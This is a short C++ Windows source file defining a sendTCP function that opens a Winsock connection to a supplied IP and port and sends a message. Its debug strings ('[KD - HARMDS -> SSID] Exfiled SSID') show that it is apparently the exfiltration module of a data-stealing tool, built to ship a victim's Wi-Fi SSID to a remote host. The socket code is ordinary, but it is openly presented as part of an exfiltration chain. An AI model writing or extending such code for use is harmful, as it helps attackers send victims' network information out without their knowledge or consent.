#include "./tcp.h"
//#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <ws2tcpip.h>
#include <string>
#pragma comment(lib, "Ws2_32.lib")

// https://learn.microsoft.com/en-us/windows/win32/api/winsock/ns-winsock-wsadata 

void sendTCP(const std::wstring& ip, int port, const std::wstring& msg) {
    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) { 
        OutputDebugStringW(L"[KD - HARMDS -> SSID] Failed to Exfil SSID");
        return; 
    }

    SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (sock == INVALID_SOCKET) { 
        OutputDebugStringW(L"[KD - HARMDS -> SSID] Failed to Exfil SSID");
        WSACleanup(); 
        return; 
    }

    sockaddr_in addr{};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(port);
    InetPtonW(AF_INET, ip.c_str(), &addr.sin_addr);

    if ((connect(sock, (sockaddr*)&addr, sizeof(addr)) != SOCKET_ERROR) && (send(sock, reinterpret_cast<const char*>(msg.c_str()), (int)msg.size(), 0) != SOCKET_ERROR)) {
        OutputDebugStringW(L"[KD - HARMDS -> SSID] Exfiled SSID");
    }
    else {
        OutputDebugStringW(L"[KD - HARMDS -> SSID] Failed to Exfil SSID");
    }

    closesocket(sock);
    WSACleanup();
    return;
}